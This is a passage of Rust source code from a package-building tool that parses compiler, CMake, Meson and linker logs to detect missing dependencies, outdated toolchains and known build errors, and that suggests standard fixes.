        "temporary failure in name resolution",
        "connection timed out",
        "operation timed out",
        "connection reset",
        "could not connect to server",
        "failed to connect to",
        "ssl connect error",
    ];
    patterns.iter().any(|pattern| lower.contains(pattern))
}

/// Detects that a repository build script rejects the Linux distribution.
/// The runner should then fall back to the generic build system.
pub fn detect_repo_script_distro_rejection(output: &str) -> bool {
    let lower = output.to_ascii_lowercase();
    [
        "distribution does not appear to be currently supported",
        "unsupported distribution",
        "unsupported distro",
        "not supported on this os",
    ]
    .iter()
    .any(|pattern| lower.contains(pattern))
}

/// Detects errors where the system `rustc` is too old for crate requirements.
///
/// Covers both common phrasings:
/// `rustc 1.85.1 is not supported by the following packages:` and
/// `package ... cannot be built because it requires rustc 1.89.0`.
/// The distribution's C++ compiler does not know a C++23 feature
/// (for example `std::ranges::to` in Ubuntu 24.04 with GCC 13).
pub fn is_compiler_too_old(output: &str) -> bool {
    let lower = output.to_ascii_lowercase();
    lower.contains("compiler doesn't support std::")
        || lower.contains("compiler does not support std::")
        || lower.contains("__cpp_lib_ranges_to_container - not found")
}

pub fn detect_outdated_rustc(output: &str) -> bool {
    let lower = output.to_ascii_lowercase();
    // A too-old Cargo does not understand modern lockfiles (version 4 needs
    // Cargo >= 1.78). That is the same case as a too-old rustc.
    if lower.contains("lock file version") && lower.contains("next-lockfile-bump") {
        return true;
    }
    // Cargo itself can be too old for the manifest. Ubuntu 24.04 ships Cargo
    // 1.75, which cannot read edition2024 at all. This is not a rustc line,
    // so it needs its own check.
    if lower.contains("edition2024")
        && (lower.contains("not stabilized in this version of cargo")
            || lower.contains("feature `edition2024` is required"))
    {
        return true;
    }
    if !lower.contains("rustc") {
        return false;
    }
    let unsupported = lower.contains("is not supported by the following packages")
        || lower.contains("is not supported by the package");
    let requires = lower.contains("requires rustc")
        || (lower.contains("cannot be built") && lower.contains("rustc"));
    unsupported || requires
}

/// General build fix that can be learned permanently.
#[derive(Debug, Clone)]
pub struct BuildFix {
    pub key: String,
    pub description: String,
    pub value: String,
}

/// Detects recurring compiler/CMake errors and returns the matching fix.
/// Searches a CMake error message for a project config package that points to
/// a nonexistent file (for example a Windows `.lib` in a Linux superbuild).
/// Returns the `.../cmake/<package>` directory that should be dropped on the
/// next attempt.
///
/// Deliberately narrow: only paths under `/work/`, only the CMake import error
/// and only config directories. That way no system package is hit by accident.
pub fn staged_cmake_config_to_drop(output: &str) -> Option<String> {
    // CMake wraps long messages ("but this file does\nnot exist").
    // So the text is normalized before the search.
    let normalized = output.split_whitespace().collect::<Vec<_>>().join(" ");
    if !normalized.contains("but this file does not exist") {
        return None;
    }
    let staging = [
        "/work/deps-build/",
        "/work/build/",
        "/work/install/",
        "/work/src/build/",
        "/work/src/deps-build/",
        "/work/src/install/",
    ];
    for raw in normalized.split_whitespace() {
        let token = raw.trim_matches(|c: char| {
            c == '"' || c == '\'' || c == ',' || c == ';' || c == ')' || c == '(' || c == ':'
        });
        if !staging.iter().any(|prefix| token.starts_with(prefix)) {
            continue;
        }
        let Some(idx) = token.find("/cmake/") else {
            continue;
        };
        let after = &token[idx + "/cmake/".len()..];
        let Some(name) = after.split('/').next() else {
            continue;
        };
        if name.is_empty()
            || name.len() > 48
            || !name
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || "_+-.".contains(c))
        {
            continue;
        }
        return Some(format!("{}{}{}", &token[..idx], "/cmake/", name));
    }
    None
}

/// Collects CMake variables that expect a library file from messages of the
/// form `Could NOT find GLEW (missing: GLEW_LIBRARIES)`.
pub fn missing_library_vars(output: &str) -> Vec<(String, String)> {
    let mut found: Vec<(String, String)> = Vec::new();
    for line in output.lines() {
        let lower = line.to_ascii_lowercase();
        if !lower.contains("could not find") || !lower.contains("missing:") {
            continue;
        }
        let Some(open) = line.find('(') else { continue };
        let Some(close) = line.rfind(')') else {
            continue;
        };
        if close <= open {
            continue;
        }
        for token in line[open + 1..close].split_whitespace() {
            let token = token.trim_matches(|c: char| c == '(' || c == ')' || c == ',');
            let Some(stem) = token
                .strip_suffix("_LIBRARIES")
                .or_else(|| token.strip_suffix("_LIBRARY"))
            else {
                continue;
            };
            if stem.is_empty()
                || stem.len() > 40
                || !stem.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
            {
                continue;
            }
            let entry = (token.to_string(), stem.to_ascii_lowercase());
            if !found.contains(&entry) {
                found.push(entry);
            }
        }
    }
    found
}

/// Like [`missing_library_vars`], but for include directories.
pub fn missing_include_vars(output: &str) -> Vec<(String, String)> {
    let mut found: Vec<(String, String)> = Vec::new();
    for line in output.lines() {
        let lower = line.to_ascii_lowercase();
        if !lower.contains("could not find") || !lower.contains("missing:") {
            continue;
        }
        let Some(open) = line.find('(') else { continue };
        let Some(close) = line.rfind(')') else {
            continue;
        };
        if close <= open {
            continue;
        }
        for token in line[open + 1..close].split_whitespace() {
            let token = token.trim_matches(|c: char| c == '(' || c == ')' || c == ',');
            let Some(stem) = token
                .strip_suffix("_INCLUDE_DIRS")
                .or_else(|| token.strip_suffix("_INCLUDE_DIR"))
            else {
                continue;
            };
            if stem.is_empty()
                || stem.len() > 40
                || !stem.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
            {
                continue;
            }
            let entry = (token.to_string(), stem.to_ascii_lowercase());
            if !found.contains(&entry) {
                found.push(entry);
            }
        }
    }
    found
}

pub fn detect_build_fixes(output: &str) -> Vec<BuildFix> {
    let lower = output.to_ascii_lowercase();
    let mut fixes = Vec::new();

    let missing_int_type = [
        "uint8_t", "uint16_t", "uint32_t", "int8_t", "int16_t", "int32_t",
    ]
    .iter()
    .any(|name| lower.contains(name));
    if missing_int_type
        && (lower.contains("does not name a type")
            || lower.contains("was not declared in this scope"))
    {
        fixes.push(BuildFix {
            key: "cstdint".to_string(),
            description: "Missing standard header <cstdint>".to_string(),
            value: "-include cstdint".to_string(),
        });
    }

    if is_cmake_policy_error(output) {
        fixes.push(BuildFix {
            key: "cmake_policy".to_string(),
            description: "CMake policy/prefix error".to_string(),
            value: "-DCMAKE_POLICY_VERSION_MINIMUM=3.5 -DCMAKE_SUPPRESS_DEVELOPER_ERRORS=ON"
                .to_string(),
        });
    }

    if is_compiler_too_old(output) {
        fixes.push(BuildFix {
            key: "newer_gxx".to_string(),
            description: "Distribution C++ compiler too old".to_string(),
            value: "install the newest available g++ and use it".to_string(),
        });
    }

    if detect_outdated_rustc(output) {
        fixes.push(BuildFix {
            key: "rustup_toolchain".to_string(),
            description: "Outdated rustc toolchain from the distribution".to_string(),
            value: "install stable toolchain via rustup".to_string(),
        });
    }

    if lower.contains("no such file or directory")
        && ["third_party/", "extern/", "libs/"]
            .iter()
            .any(|dir| lower.contains(dir))
    {
        fixes.push(BuildFix {
            key: "submodules".to_string(),
            description: "Missing Git submodules in the source tree".to_string(),
            value: "git submodule update --init --recursive".to_string(),
        });
    }

    fixes
}

/// Specific CMake 4.x error: source_group is not a prefix of the file path.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct SourceGroupError {
    pub file: String,
    pub line: usize,
    /// Absolute file path from the error message, if present.
    pub hint: Option<String>,
}

/// Detects `CMake Error at <file>:<line> (source_group): ... is not a prefix of file`.
pub fn detect_source_group_error(output: &str) -> Option<SourceGroupError> {
    // Line-based: works with a raw log as well as with `[err]`/`[out]`
    // prefixed lines and with messages spread over several lines.
    let lines: Vec<&str> = output.lines().collect();
    let hint_re = Regex::new(r#"is not a prefix of file[^"]*"([^"]+)""#).ok();
    for (index, line) in lines.iter().enumerate() {
        let Some(position) = line.find("CMake Error at ") else {
            continue;
        };
        if !line[position..].contains("(source_group)") {
            continue;
        }
        let rest = &line[position + "CMake Error at ".len()..];
        let token = rest.split_whitespace().next()?;
        let (file, line_text) = token.split_once(':')?;
        let line_number: usize = line_text.parse().ok()?;

        let end = (index + 6).min(lines.len());
        let window = &lines[index..end];
        if !window.iter().any(|candidate| {
            candidate
                .to_ascii_lowercase()
                .contains("is not a prefix of file")
        }) {
            continue;
        }
        let window_text = window.join("\n");
        let hint = hint_re
            .as_ref()
            .and_then(|regex| regex.captures(&window_text))
            .map(|found| found[1].to_string());
        return Some(SourceGroupError {
            file: file.to_string(),
            line: line_number,
            hint,
        });
    }
    None
}

/// Known CMake 4.x policy errors including nested ExternalProjects.
pub fn is_cmake_policy_error(output: &str) -> bool {
    let lower = output.to_ascii_lowercase();
    (lower.contains("source_group") && lower.contains("is not a prefix of file"))
        || (lower.contains("compatibility with cmake <")
            && (lower.contains("3.5") || lower.contains("3.10")))
}

/// Reads `option(<NAME> "<doc>" <DEFAULT>)` from CMake files and returns
/// the matching `-D` flags for system libraries or shared libraries.
pub fn cmake_option_flags_from_text(
    text: &str,
    prefer_system: bool,
    prefer_shared: bool,
) -> Vec<String> {
    let Ok(regex) =
        Regex::new(r#"(?m)^\s*option\s*\(\s*([A-Za-z0-9_]+)\s+"[^"]*"\s+(ON|OFF)\s*\)"#)
    else {
        return Vec::new();
    };
    let mut flags: Vec<String> = Vec::new();
    for found in regex.captures_iter(text) {
        let name = &found[1];
        let upper = name.to_ascii_uppercase();
        let default_on = &found[2] == "ON";
        if prefer_system && upper.contains("SYSTEM") && !default_on {
            let flag = format!("-D{name}=ON");
            if !flags.contains(&flag) {
                flags.push(flag);
            }
        }
        if prefer_shared && upper.ends_with("_STATIC") && default_on {
            let flag = format!("-D{name}=OFF");
            if !flags.contains(&flag) {
                flags.push(flag);
            }
        }
    }
    flags
}

/// Parses generic CMake hints such as `or pass -DFOO_BAR=ON`.
pub fn cmake_alternative_flags(output: &str) -> Vec<String> {
    let Ok(regex) = Regex::new(r"(?:or\s+)?(?:pass|set)\s+(-D[A-Za-z0-9_]+=[A-Za-z0-9_./-]+)")
    else {
        return Vec::new();
    };
    let mut flags: Vec<String> = Vec::new();
    for found in regex.captures_iter(output) {
        // Punctuation from running text is not part of the flag value.
        let flag = found[1].trim_end_matches(['.', ',', ';', ':']).to_string();
        if !flag.ends_with('=') && !flags.contains(&flag) {
            flags.push(flag);
        }
    }
    flags
}

/// With `DSO missing from command line` the linker names the library missing
/// from the link line. The name is unambiguous and may be passed on as a
/// linker flag.
pub fn dso_missing_libraries(output: &str) -> Vec<String> {
    let regex = compiled_regex(
        r"(?i)lib([A-Za-z0-9_+.-]+)\.so(?:\.[0-9]+)*:\s*error adding symbols: DSO missing from command line",
    );
    let mut libraries: Vec<String> = Vec::new();
    for caps in regex.captures_iter(output) {
        let name = &caps[1];
        if name.is_empty()
            || name.len() > 64
            || !name
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || "._+-".contains(c))
        {
            continue;
        }
        if !libraries.iter().any(|seen| seen == name) {
            libraries.push(name.to_string());
        }
    }
    libraries
}

/// The last line that describes a real build error. For the final message it
/// is more meaningful than the last guessed package name.
pub fn last_build_error(output: &str) -> Option<String> {
    output
        .lines()
        .map(str::trim)
        .rev()
        .find(|line| {
            let lower = line.to_ascii_lowercase();
            lower.contains("error adding symbols")
                || lower.contains("undefined reference")
                || lower.contains("cannot find -l")
                || lower.contains("cmake error")
                || lower.contains("fatal error")
                || lower.starts_with("error:")
        })
        .map(|line| line.chars().take(300).collect())
}

/// Generic words are not command-line tools.
fn is_generic_tool_word(name: &str) -> bool {
    matches!(
        name.to_ascii_lowercase().as_str(),
        // CMake object kinds: "get_property could not find TARGET GLEW::glew_s"
        // names no dependency, only a CMake target. The list below already
        // covers "header", "target" and "tool".
        "variable" | "property" | "directory" | "cache" | "source" | "component"
            | "config" | "policy" | "generator" | "toolchain" | "interface"
            | "imported" | "alias" | "range"
            | "tool"
            | "tools"
            | "command"
            | "program"
            | "package"
            | "library"
            | "file"
            | "module"
            | "dependency"
            | "dependencies"
            | "required"
            | "found"
            | "not"
            | "or"
            | "too"
            | "old"
            | "in"
            | "on"
            | "the"
            | "a"
            | "an"
            | "version"
            | "path"
            | "installed"
            | "binary"
            | "header"
            | "cmake"
            | "pkgconfig"
            | "configure"
            | "libraries"
            | "packages"
            | "files"
            | "modules"
            | "headers"
            | "components"
            | "missing"
            | "available"
            | "compiler"
            | "compilers"
            | "linker"
            | "target"
            | "documentation"
            | "docs"
            | "help"
            | "usage"
            | "examples"
            | "information"
            | "reference"
            | "manual"
            // Common English filler words from status messages
            // (for example "libraries were not found").
            | "were"
            | "was"
            | "are"
            | "is"
            | "be"
            | "been"
            | "being"
            | "have"
            | "has"
            | "had"
            | "do"
            | "does"
            | "did"
            | "can"
            | "could"
            | "may"
            | "might"
            | "must"
            | "shall"
            | "should"
            | "will"
            | "would"
            | "some"
            | "all"
            | "any"
            | "no"
            | "this"
            | "that"
            | "these"
            | "those"
            | "they"
            | "them"
            | "their"
            | "there"
            | "which"
            | "who"
            | "what"
            | "when"
            | "where"
            | "and"
            | "but"
            | "if"
            | "then"
            | "so"
            | "such"
    )
}

/// A CMake finder parsed a broken or empty version.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct FinderIssue {
    pub module: String,
    pub found: String,
    pub required: String,
}

fn is_broken_version_probe(version: &str) -> bool {
    let version = version.trim();
    if version.is_empty()
        || version.eq_ignore_ascii_case("unknown")
        || version.eq_ignore_ascii_case("none")
        || version.eq_ignore_ascii_case("not found")
    {
        return true;
    }
    // Broken finders yield sequences like ".", ".." or "...".
    if version.chars().all(|c| matches!(c, '.' | ',' | '?' | '!')) {
        return true;
    }
    !version
        .chars()
        .next()
        .map(|c| c.is_ascii_digit())
        .unwrap_or(false)
}

/// Detects messages like
/// `ExampleModule version .. found ..., but at least version 3.3 is required`.
/// The package is installed here; the project's finder only parses the
/// version wrong. Such cases must not count as a missing package.
pub fn detect_finder_issues(output: &str) -> Vec<FinderIssue> {
    let Ok(regex) = Regex::new(
        r"(?i)^\s*(?:--\s*)?([A-Za-z0-9][A-Za-z0-9_+\-]*)\s+version\s*:?\s*(.*?)\s+found\b.*?\b(?:but\s+)?at least version\s+([0-9][A-Za-z0-9_.\-]*)",
    ) else {
        return Vec::new();
    };
    let mut issues: Vec<FinderIssue> = Vec::new();
    for line in output.lines() {
        let Some(caps) = regex.captures(line.trim()) else {
            continue;
        };
        let found = caps[2].trim().to_string();
        if !is_broken_version_probe(&found) {
            continue;
        }
        let issue = FinderIssue {
            module: caps[1].to_string(),
            found,
            required: caps[3].to_string(),
        };
        if !issues
            .iter()
            .any(|existing| existing.module.eq_ignore_ascii_case(&issue.module))
        {
            issues.push(issue);
        }
    }
    issues
}

/// Compiles each pattern only once. The patterns are fixed, so the cache does
/// not grow - without it about 25 new regexes were built per analysis call.
fn compiled_regex(pattern: &str) -> &'static Regex {
    use std::sync::{LazyLock, Mutex};
    static CACHE: LazyLock<Mutex<std::collections::HashMap<&'static str, &'static Regex>>> =
        LazyLock::new(|| Mutex::new(std::collections::HashMap::new()));
    let mut cache = CACHE
        .lock()
        .unwrap_or_else(|poisoned| poisoned.into_inner());
    if let Some(found) = cache.get(pattern) {
        return found;
    }
    let compiled: &'static Regex = Box::leak(Box::new(Regex::new(pattern).expect("valid regex")));
    cache.insert(compiled.as_str(), compiled);
    compiled
}

/// Lines that a package manager or git2pkg itself writes, not a compiler.
///
/// They belong to the log, but never describe a missing dependency.
fn is_package_manager_noise(line: &str) -> bool {
    let lower = line.to_ascii_lowercase();
    const NOISE: &[&str] = &[
        "refreshing service",
        "loading repository data",
        "reading installed packages",
        "no matching items found",
        "no provider of",
        "not found in package names",
        "trying capabilities",
        "checking for file conflicts",
        "retrieving package",
        "building repository",
        "is not installed",
    ];
    if NOISE.iter().any(|pattern| lower.contains(pattern)) {
        return true;
    }
    // git2pkg's own log lines (written by the generated scripts).
    [
        "[pkg]",
        "[strategy]",
        "[retry]",
        "[learn]",
        "[heal]",
        "[pre]",
        "[cmake]",
        "[cache]",
        "[deps]",
        "[stub]",
    ]
    .iter()
    .any(|tag| lower.starts_with(tag))
}

pub fn analyze_output(output: &str) -> Vec<MissingDep> {
    let header_re = compiled_regex(r"fatal error:\s*([^\s:]+):\s*No such file or directory");
    // g-ir-scanner: "Couldn't find include 'GObject-2.0.gir'". It is a data
    // file like a header; the package file database names its owner.
    let gir_include_re = compiled_regex(r#"(?i)couldn't find include\s+'([^']+\.gir)'"#);
    let pkg_re = compiled_regex(r"No package '([^']+)' found");
    // CMake's FindPkgConfig: "None of the required 'fftw3' found".
    let pkg_required_re = compiled_regex(r"None of the required '([^']+)' found");
    // Project messages: "Neither webkit2gtk-4.1 nor webkit2gtk-4.0
    // was found." They name pkg-config names; a package is called the same
    // on many distributions.
    let pkg_name_token_re = compiled_regex(r"[A-Za-z][A-Za-z0-9+_.]*-[0-9]+(?:\.[0-9]+)*");
    let pkg2_re = compiled_regex(r"Package '([^']+)'[^\n]*not found");
    let cmake_find_re = compiled_regex(r"(?i)Could\s+NOT\s+find\s+([A-Za-z0-9_+\-]+)");
    // Projects wrap the same check in their own wording: "Failed to find
    // XercesC (missing: XercesC_LIBRARY ...)". The dependency is the same.
    let failed_find_re = compiled_regex(r"(?i)Failed\s+to\s+find\s+([A-Za-z0-9_+\-]+)");
    let cmake_config_re = compiled_regex(
        r#"(?i)Could not find a package configuration file provided by "([A-Za-z0-9_+\-]+)""#,
    );
    // `nasm/yasm not found or too old`, `<tool> not found`,
    // `configure: error: ... <tool> not found`, `command not found: <tool>`.
    let tool_re = compiled_regex(
        r"(?i)\b([A-Za-z0-9_+\-]+)(?:/[A-Za-z0-9_+\-]+)?(?:\s+(?:or|too|old|in|on|the|PATH|path|version|installed))*\s+not found(?:\s+(?:in|on|the|PATH|path))?",
    );
    let cmd_tool_re = compiled_regex(r"(?i)command not found:\s*([A-Za-z0-9_+\-]+)");
    let shell_cmd_re = compiled_regex(r"(?i)([A-Za-z0-9_.\-]+):\s*command not found");
    // GNU make reports a command that cannot be executed as
    // `make[1]: <tool>: No such file or directory` (exit status 127).
    let make_tool_re = compiled_regex(
        r"(?im)^\s*make(?:\[\d+\])?:\s+([A-Za-z0-9_+.\-]+):\s*No such file or directory",
    );
    let tool_quoted_re =
        compiled_regex(r#"(?i)(?:tool|executable|program)\s+['\"]([A-Za-z0-9_+.\-]+)['\"]"#);
    // CMake: "Example-Tool requested but executable not found".
    let requested_tool_re =
        compiled_regex(r"(?i)\b([A-Za-z0-9_+\-]+)\s+requested\s+but\s+executable\s+not\s+found");
    // CMake modules report missing data packages for example as
    // "Missing wayland-protocols pkgdatadir".
    let pkgdata_re = compiled_regex(r"(?i)missing\s+([A-Za-z0-9_+.\-]+)\s+pkgdatadir");
    // Linker: `/usr/bin/ld: cannot find -lssl` or `-l:libssl.so`. The package
    // provides the library, but not (yet) the `.so` development file.
    let library_re = compiled_regex(r"cannot find -l:?([A-Za-z0-9_+.\-]+)");
    // Autoconf projects report missing libraries as
    // "configure: error: cannot find required curses/ncurses library".
    let required_library_re = compiled_regex(
        r"(?i)cannot find (?:the )?required\s+([A-Za-z0-9_+.\-]+(?:/[A-Za-z0-9_+.\-]+)*)\s+library",
    );
    // CMake error blocks often name the module only in the finder's file name
    // or in the message "Unable to find requested <Name> installation".
    let find_module_re = compiled_regex(r"(?i)Find([A-Za-z0-9_+\-]+)\.cmake");
    let requested_cmake_re =
        compiled_regex(r"(?i)Unable to find requested\s+([A-Za-z0-9_+\-]+)\s+installation");
    let find_package_call_re = compiled_regex(r"(?i)find_package\s*\(\s*([A-Za-z0-9_+\-]+)");
    let cmake_program_names_re =
        compiled_regex(r"(?i)using the following names:\s*([A-Za-z0-9_+.\-]+)");
    let cmake_missing_header_re = compiled_regex(r#"(?i)Cannot find .*?header file\s+'([^']+)'"#);
    let cmake_missing_library_re = compiled_regex(r#"(?i)Cannot find .*?library\s+'([^']+)'"#);
    // Meson: `Dependency "libavformat" not found (tried pkg-config and cmake)`.
    // A plain `Run-time dependency X found: NO` is only the feature summary:
    // when the configure step succeeds it names an optional dependency that
    // the project already decided to build without, so it must not become a
    // package installation. Required dependencies abort with the ERROR line.
    let meson_dep_re = compiled_regex(r#"(?i)dependency\s+"?([A-Za-z0-9_+.\-]+)"?\s+not found"#);
    // With --wrap-mode=nodownload a required dependency that only exists as a
    // downloadable fallback aborts here. The dependency is named on the line
    // before; optional fallbacks are disabled without this ERROR.
    let meson_wrap_re = compiled_regex(
        r"(?i)Looking for a fallback subproject for the dependency\s+([A-Za-z0-9_+.\-]+)",
    );
    // Meson prints `Program 'foo' found: NO` and also the unquoted path form
    // `Program /usr/bin/foo found: NO`; the basename is the tool.
    let meson_program_re = compiled_regex(r"(?i)program\s+'?([^'\s]+)'?\s+found:\s*NO");
    // A `found: NO` line is usually an optional feature summary. Only when the
    // same configure aborts with "You need to have <name> installed" is the
    // module required; the found line names the exact pkg-config module.
    let meson_found_no_re =
        compiled_regex(r"(?i)run-time dependency\s+'?([A-Za-z0-9_+.\-]+)'?\s+found:\s*NO");
    let meson_need_re = compiled_regex(r"(?i)you need to have\s+([A-Za-z0-9_+.\-]+)\s+installed");
    // Some Meson versions omit the `Program ...` line and only report the
    // broken tool variable. The path names the missing tool as well.
    let meson_tool_variable_re =
        compiled_regex(r#"(?i)tool variable\s+'[^']+'\s+contains erroneous value:\s*'([^']+)'"#);
    // A shell configure step prints many "Checking for package X... not
    // found" lines, including alternatives the project accepts (json vs
    // json-c) and optional features. Only the explicit "You need package X in
    // order to compile" line names a required package; treating every check as
    // missing made the resolver chase a module whose alternative was found.
    let configure_needed_re =
        compiled_regex(r"(?i)you need package\s+([A-Za-z0-9._+-]+)\s+in order to compile");
    // A missing command is different: the project's default build target often
    // needs it (a man page generator, for example), and installing it is
    // harmless when the check was optional.
    let configure_command_re =
        compiled_regex(r"(?i)checking for command\s+([A-Za-z0-9._+-]+)\s*\.\.\.\s*not found");
    // Bundled find modules: "Neither Imath (OpenEXR v3) nor IlmBase ... can be found!"
    let neither_re = compiled_regex(r"(?i)neither\s+([A-Za-z0-9_+\-]+)\s+.*can be found");
    // CMake wording of the same check: "Neither webkit2gtk-4.1 nor
    // webkit2gtk-4.0 was found." Both names are pkg-config modules.
    let neither_nor_re = compiled_regex(
        r"(?i)neither\s+([A-Za-z0-9_+.\-]+)\s+nor\s+([A-Za-z0-9_+.\-]+)\s+(?:was|can be|is)",
    );

    let mut deps: Vec<MissingDep> = Vec::new();
    let mut in_cmake_error = false;
    let mut cmake_block_has_module = false;
    let mut meson_wrap_dependency: Option<String> = None;
    let mut meson_missing_dependency: Option<String> = None;

    for line in output.lines() {
        let trimmed = line.trim();
        // Status output of the package managers is not a dependency
        // description. The build log carries the manager's own messages
        // ("Refreshing service", "Loading repository data", "Reading installed
        // packages"), and analysing them turned status words into packages: the
        // resolver tried to install 'loading', 'reading' and 'refreshing'.
        if is_package_manager_noise(trimmed) {
            in_cmake_error = false;
            cmake_block_has_module = false;
            continue;
        }
        // Success messages like `-- Found EXPAT: ... (found version "2.10.0")`
        // are not errors and must never reach the resolver.
        if trimmed.to_ascii_lowercase().starts_with("-- found ") {
            continue;
        }
        let lower = trimmed.to_ascii_lowercase();
        if lower.contains("cmake error") {
            in_cmake_error = true;
            cmake_block_has_module = false;
        } else if lower.starts_with("-- ")
            || lower.starts_with("[build]")
            || lower.starts_with("[pkg]")
        {
            in_cmake_error = false;
            cmake_block_has_module = false;
        }
        // Pure status messages like `-- XYZ NOT found, using bundled version...`
        // are not missing system dependencies.
        if lower.starts_with("-- ")
            && (lower.contains("using bundled")
                || lower.contains("using internal")
                || lower.contains("optional"))
        {
            continue;
        }

        for caps in header_re.captures_iter(trimmed) {
            push_unique(&mut deps, MissingDep::Header(caps[1].to_string()));
        }
        for caps in gir_include_re.captures_iter(trimmed) {
            let name = &caps[1];
            if name
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || "._+-/".contains(c))
            {
                push_unique(&mut deps, MissingDep::Header(name.to_string()));
            }
        }
        for caps in pkg_re.captures_iter(trimmed) {
            push_unique(&mut deps, MissingDep::PkgConfig(caps[1].to_string()));
        }
        for caps in configure_needed_re.captures_iter(trimmed) {
            push_unique(&mut deps, MissingDep::PkgConfig(caps[1].to_string()));
        }
        for caps in configure_command_re.captures_iter(trimmed) {
            push_unique(&mut deps, MissingDep::Tool(caps[1].to_string()));
        }
        for caps in pkg_required_re.captures_iter(trimmed) {
            push_unique(&mut deps, MissingDep::PkgConfig(caps[1].to_string()));
        }
        // "Neither webkit2gtk-4.1 nor webkit2gtk-4.0 was found." - the
        // negation sits at the start of the sentence, not before "found".
        let not_found_line = {
            let lower_line = trimmed.to_ascii_lowercase();
            lower_line.contains("was not found")
                || (lower_line.contains("was found")
                    && (lower_line.contains("neither") || lower_line.contains(" nor ")))
        };
        if not_found_line {
            for found in pkg_name_token_re.find_iter(trimmed) {
                let name = found.as_str().trim_end_matches(".pc");
                if name.len() >= 3 {
                    push_unique(&mut deps, MissingDep::PkgConfig(name.to_string()));
                }
            }
        }
        for caps in pkg2_re.captures_iter(trimmed) {
            push_unique(&mut deps, MissingDep::PkgConfig(caps[1].to_string()));
        }
        if let Some(caps) = meson_wrap_re.captures(trimmed) {
            meson_wrap_dependency = Some(caps[1].to_string());
        }
        if lower.contains("error: automatic wrap-based subproject downloading is disabled") {
            if let Some(name) = meson_wrap_dependency.take() {
                push_unique(&mut deps, MissingDep::PkgConfig(name));
            }
        } else if !lower.contains("error")
            && lower.contains("subproject ")
            && lower.contains("is buildable: no")
        {
            meson_wrap_dependency = None;
        }
        for caps in meson_dep_re.captures_iter(trimmed) {
            push_unique(&mut deps, MissingDep::PkgConfig(caps[1].to_string()));
        }
        if let Some(caps) = meson_found_no_re.captures(trimmed) {
            meson_missing_dependency = Some(caps[1].to_string());
        }
        if let Some(caps) = meson_need_re.captures(trimmed) {
            let base = &caps[1];
            if let Some(module) = meson_missing_dependency.take() {
                if module.starts_with(base) {
                    push_unique(&mut deps, MissingDep::PkgConfig(module));
                }
            }
        }
        for caps in meson_program_re.captures_iter(trimmed) {
            let raw = &caps[1];
            let name = raw.rsplit('/').next().unwrap_or(raw);
            if !is_generic_tool_word(name) {
                push_unique(&mut deps, MissingDep::Tool(name.to_string()));
            }
        }
        for caps in meson_tool_variable_re.captures_iter(trimmed) {
            let raw = &caps[1];
            let name = raw.rsplit('/').next().unwrap_or(raw);
            if !is_generic_tool_word(name) {
                push_unique(&mut deps, MissingDep::Tool(name.to_string()));
            }
        }
        for caps in neither_nor_re.captures_iter(trimmed) {
            for name in [&caps[1], &caps[2]] {
                if !is_generic_tool_word(name) {
                    push_unique(&mut deps, MissingDep::PkgConfig(name.to_string()));
                }
            }
        }
        for caps in neither_re.captures_iter(trimmed) {
            let name = &caps[1];
            if !is_generic_tool_word(name) {
                push_unique(&mut deps, MissingDep::CMakeModule(name.to_string()));
            }
        }
        for caps in failed_find_re.captures_iter(trimmed) {
            let name = &caps[1];
            if is_generic_tool_word(name) {
                continue;
            }
            push_unique(&mut deps, MissingDep::CMakeModule(name.to_string()));
        }
        for caps in cmake_find_re.captures_iter(trimmed) {
            let name = &caps[1];
            // `Could not find a package configuration file ...` yields `a`;
            // CMake object kinds such as TARGET or VARIABLE are not modules.
            if name.eq_ignore_ascii_case("a") || is_generic_tool_word(name) {
                continue;
            }
            push_unique(&mut deps, MissingDep::CMakeModule(name.to_string()));
        }
        for caps in cmake_config_re.captures_iter(trimmed) {
            push_unique(&mut deps, MissingDep::CMakeModule(caps[1].to_string()));
        }
        if in_cmake_error {
            let mut found_module = false;
            // A path under /usr/share/cmake/... is a module of CMake itself
            // (for example FindPackageHandleStandardArgs.cmake in an error
            // line) - no missing dependency follows from it.
            let stock_module_line = trimmed.contains("/share/cmake");
            for caps in find_module_re.captures_iter(trimmed) {
                if stock_module_line {
                    continue;
                }
                push_unique(&mut deps, MissingDep::CMakeModule(caps[1].to_string()));
                found_module = true;
            }
            for caps in requested_cmake_re.captures_iter(trimmed) {
                push_unique(&mut deps, MissingDep::CMakeModule(caps[1].to_string()));
                found_module = true;
            }
            for caps in find_package_call_re.captures_iter(trimmed) {
                push_unique(&mut deps, MissingDep::CMakeModule(caps[1].to_string()));
                found_module = true;
            }
            if found_module {
                cmake_block_has_module = true;
            }
            for caps in cmake_program_names_re.captures_iter(trimmed) {
                let name = &caps[1];
                if !is_generic_tool_word(name) {
                    push_unique(&mut deps, MissingDep::Tool(name.to_string()));
                }
            }
            if !cmake_block_has_module {
                for caps in cmake_missing_header_re.captures_iter(trimmed) {
                    push_unique(&mut deps, MissingDep::Header(caps[1].to_string()));
                }
                for caps in cmake_missing_library_re.captures_iter(trimmed) {
                    let name = caps[1].trim_start_matches("lib").trim_end_matches(".so");
                    if !name.is_empty() && name.len() <= 64 {
                        push_unique(&mut deps, MissingDep::Library(name.to_string()));
                    }
                }
            }
        }
        if !in_cmake_error {
            for caps in tool_re.captures_iter(trimmed) {
                let name = &caps[1];
                if !is_generic_tool_word(name) {
                    push_unique(&mut deps, MissingDep::Tool(name.to_string()));
                }
            }
            for caps in tool_quoted_re.captures_iter(trimmed) {
                let name = &caps[1];
                if !is_generic_tool_word(name) {
                    push_unique(&mut deps, MissingDep::Tool(name.to_string()));
                }
            }
        }
        // Even inside a CMake error block a missing program is a tool.
        for caps in requested_tool_re.captures_iter(trimmed) {
            let name = &caps[1];
            if !is_generic_tool_word(name) {
                push_unique(&mut deps, MissingDep::Tool(name.to_string()));
            }
        }
        // Explicit shell errors stay tool errors inside CMake blocks too.
        for caps in cmd_tool_re.captures_iter(trimmed) {
            let name = &caps[1];
            if !is_generic_tool_word(name) {
                push_unique(&mut deps, MissingDep::Tool(name.to_string()));
            }
        }
        for caps in shell_cmd_re.captures_iter(trimmed) {
            let name = &caps[1];
            if !is_generic_tool_word(name) {
                push_unique(&mut deps, MissingDep::Tool(name.to_string()));
            }
        }
        for caps in make_tool_re.captures_iter(trimmed) {
            let name = &caps[1];
